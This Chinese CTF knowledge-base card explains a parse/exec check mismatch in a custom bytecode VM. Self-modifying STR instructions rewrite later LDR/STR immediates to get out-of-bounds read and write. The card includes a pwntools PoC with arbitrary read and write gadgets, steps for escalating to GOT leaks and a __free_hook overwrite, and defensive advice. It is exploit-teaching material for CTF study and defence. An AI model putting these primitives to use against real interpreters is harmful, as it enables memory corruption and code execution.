---
id: ctf-pwn-vm-self-modifying-bytecode-parse-exec-mismatch-oob-rw
title: VM 预检(parse)与执行(exec)不一致 + 自修改字节码：执行期改写 LDR/STR 立即数绕过偏移边界检查，得到越界读写
type: scenario
domain: ctf
path: ctf/pwn
technique: vm-self-modifying-bytecode-parse-exec-mismatch-oob-rw
tags:
- ctf
- pwn
- vm
- bytecode
- self-modifying
- out-of-bounds-read-write
- bounds-check
- interpreter
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1435
  verified_at: '2026-12-20T19:18:52+08:00'
  notes: 已对照原文与图 04-17 核对：parse 阶段对全代码区做 opcode 与 LDR/STR 立即数偏移上界预检，exec 阶段用有符号立即数且不再复查边界，形成越界读写；原文未给 flag 原值，未复现；dedup 无同链重复
url: /docs/ctf/pwn/ctf-pwn-vm-self-modifying-bytecode-parse-exec-mismatch-oob-rw/
draft: false
kb_aliases:
- VM 自修改字节码
- 自修改字节码绕过预检
- parse 预检绕过
- 预检与执行不一致
- LDR/STR 立即数覆写
- 虚拟机越界读写
- 字节码自修改越界
---

## 一句话结论

VM 解释器先用 parse 对整个代码区做静态预检（opcode 合法性与 LDR/STR 立即数偏移上界），通过后才进入 exec 解释执行；exec 不再复查边界，且把同一偏移按有符号 32 位解释。由于 STR 能写代码区自身，攻击者构造「预检时全部合法、执行时自修改」的字节码：先用一条 STR 覆盖后续 LDR/STR 的 4 字节立即数（如改成 0x1003 或负数），随即获得相对代码段的越界读/写原语。

## 原理

- **两遍模型**：主循环先 `parse(cpu)` 线性扫描代码区（只扫 `pc <= 0x7FF`，即 0x800 字节代码区），逐条解码校验；通过后再 `exec(cpu)` 执行。exec 中 LDR/STR 的地址 = `code_base + next_pc + (signed int)imm`（next_pc = 该指令地址 + 6），没有任何上界判断。
- **校验与执行的语义不一致**：parse 对同一条 LDR/STR 做的是 `if (pc + (unsigned int)imm > 0xFFC) goto FAULT;`——无符号比较，静态字节码里直接写负数会变成大无符号数被拒；但 exec 把 imm 强转成 `(signed int)` 再做指针加，负偏移实际可用。预检只证明了「静态值在 [0, 0xFFC] 内」，exec 却接受任意 signed 32 位。
- **代码段可写**：代码区是 `calloc(0x1000)` 的堆内存，VM 栈用同一块的后 0x800 字节（sp 从 0x200 递减，PUSH 写 `CODE_END + 4*sp`）。STR 的目标地址就是 `code_base + next_pc + imm`，所以它能落回代码区内任意字节——包括后续指令的立即数字段。没有 W^X，也没有把代码段设为只读。
- **自修改绕过**：预检时所有指令的立即数都在范围内（合法）；exec 执行到中途时，先一条 STR 把后面某条 LDR/STR 的 4 字节立即数改掉（parse 已结束，不会再读），于是那条指令按新的越界立即数计算地址：正偏移可越过 0x1000 的 calloc 块读/写后续堆；负偏移（补码）可访问 code_base 之前的内存，32 位有符号偏移足以覆盖非 PIE 的 0x604xxx 段（BSS/GOT）。
- **为什么其余检查挡不住**：parse 的结论只对静态字节码成立；exec 不逐指令复查；STR 写代码区不被禁止。

## 触发条件

- 自定义指令集 VM / 字节码解释器，「先校验（parse/verify）后执行（exec）」分两遍完成；
- 预检对偏移字段做上界检查，但执行阶段用有符号解释或不复查（或校验与使用的类型、位宽不一致）；
- VM 指令可以写代码区（代码和数据共享可写内存，或访存指令可寻址到代码区）；
- 攻击者能把字节码写进代码区并触发执行（本卡场景通过内嵌 gdbstub 的 `M` 包写内存、`Z0`+`c` 运行，见关联卡）。

## 利用步骤

1. 逆向指令集：确认 opcode 表、LDR/STR 编码（6 字节：opcode + 1 字节寄存器号 + 4 字节立即数）以及「立即数相对下一条指令」的寻址语义（next_pc = 指令地址 + 6）。
2. 对比 parse 与 exec 对 LDR/STR 的检查：parse 有 `pc + (unsigned int)imm > 0xFFC → FAULT`，exec 没有检查且用 `(signed int)imm`。
3. 构造自修改读 gadget：`MOV R15, 0x1003; STR R15, 0x2; LDR R15, 0`。第二条 STR 的 next_pc 恰好是第三条 LDR 的地址，`+2` 正好落在 LDR 的 4 字节立即数字段上；于是第三条变成 `LDR R15, 0x1003`，读出 `code_base + next_pc + 0x1003` 的 DWORD。
4. 构造自修改写 gadget：`MOV R1, 0x1003; STR R1, 0x8; MOV R1, 0xdeadbeef; STR R1, 0`。第一条 STR 覆盖最后一条 STR 的立即数，最后一条 STR 把 0xdeadbeef 写到越界地址。
5. 套上 `arbitrary_read/arbitrary_write` 包装（把目标偏移减去壳内位置常量再放进 MOV 立即数），得到相对代码基址的 32 位任意读/写；负偏移用 32 位补码并按关联卡泄露的基准指针换算。
6. 升级利用：泄堆地址 → 泄 libc（读 GOT）→ 写 `__free_hook` 等（见关联卡）。

## PoC

```python
from pwn import p8, p32

def MOVN(reg, imm):  return p8(0x42) + p8(reg) + p32(imm & 0xffffffff)   # MOV reg, imm32
def ADDN(reg, imm):  return p8(0x43) + p8(reg) + p32(imm & 0xffffffff)
def STR(reg, off):   return p8(0x0b) + p8(reg) + p32(off & 0xffffffff)   # STR reg, [next_pc+off]
def LDR(reg, off):   return p8(0x0a) + p8(reg) + p32(off & 0xffffffff)   # LDR reg, [next_pc+off]
def PUSHN(num):      return p8(0x4e) + p32(num & 0xffffffff)

# 预检时全部合法（LDR 立即数 0、STR 偏移 2），执行时 STR 把 LDR 立即数改成 0x1003
selfmod_read  = MOVN(0xf, 0x1003) + STR(0xf, 0x2) + LDR(0xf, 0)
# 执行时第一条 STR 覆盖最后一条 STR 的立即数，把 0xdeadbeef 写到越界地址
selfmod_write = MOVN(0x1, 0x1003) + STR(0x1, 0x8) + MOVN(0x1, 0xdeadbeef) + STR(0x1, 0)

def arbitrary_read(target_offset, pc):
    # 读 code_base+target_offset 到 r15；pc = 本壳在代码区的写入位置
    if target_offset >= 0:
        payload = MOVN(0xf, target_offset - pc - 0x12)
    else:  # 负偏移：以 code_base+0x1020（泄露指针 leak_heap）为基准换算
        t = target_offset & 0xffffffff
        payload = MOVN(0xf, t - pc + 0x100e)
    return payload + STR(0xf, 0x2) + LDR(0xf, 0)

def arbitrary_write(target_offset, pc, content):
    # 写 content 到 code_base+target_offset
    if target_offset >= 0:
        payload = MOVN(0x1, target_offset - pc - 0x18)
    else:  # 负偏移：以 code_base+0x1020 为基准换算
        t = target_offset & 0xffffffff
        payload = MOVN(0x1, t - pc + 0x1008)
    return payload + STR(0x1, 0x8) + MOVN(0x1, content) + STR(0x1, 0)
```

说明：偏移常量 -0x12 / -0x18 来自壳内 LDR/STR 的 next_pc；0x100e = 0x1020 - 0x12、0x1008 = 0x1020 - 0x18。预检通过后，壳中静态写下的立即数（0 / 0x2 / 0x8）始终合法，越界值只由运行期的 STR 注入。

## 变体与关联

- **变体（栈上 shellcode 绕过）**：parse 只线性扫描代码区（pc <= 0x7FF）。把越界 shellcode 写到 VM 栈区（0x800 之后、parse 不看的区域），代码区填满 NOP（0x15），再让 PC 跳到栈上的 shellcode，同样绕过预检。
- **变体（校验/使用不一致的同族）**：校验位宽截断（8 位检查 vs 12 位使用）、无符号校验 + 有符号使用、只校验寄存器号不校验偏移、负数下标等。
- 关联：[[ctf-pwn-embedded-gdbstub-rsp-protocol-vm-drive]]（本场景用 gdbstub 的 M/Z0/c 包写代码区并驱动执行）、[[ctf-pwn-vm-gdbstub-breakpoint-fastbin-heap-leak]]（泄堆地址）、[[ctf-pwn-vm-32bit-oob-rw-code-end-push-freehook]]（把越界读写升级为宿主 __free_hook 劫持）。
- 同类卡：[[ctf-pwn-custom-risc-vm-offset-width-mismatch-oob-rw]]、[[ctf-pwn-bytecode-vm-signed-offset-oob-write-global-command-system]]。
- 边界：指令编码（0x42/0x0a/0x0b/0x4e 等）与 parse 的 0xFFC/0x7FF 常量都是该 VM 的；换 VM 需按其指令集重算壳内偏移常量。

## 检测与防御

- 把校验与执行合并：在 exec 取指时对每条指令的立即数/偏移做一次范围校验，且校验与地址计算用同一个已校验的类型化值（先算 idx，再统一无符号比较），不要 parse 用 unsigned、exec 用 signed。
- 代码区只读（W^X）或指令与数据分离：把代码段映射为只读可执行，STR 不允许写代码区；至少对写入代码区的动作单独白名单。
- 不要只依赖「执行前的一次性静态预检」——预检后代码段若可被 VM 自己改，预检结论就失效；可在每条指令执行前比对预检哈希或重新校验。
- 检测：对 VM 做差分 fuzz（随机构造指令序列，比对 parse 接受的立即数在 exec 中实际计算出的地址）。
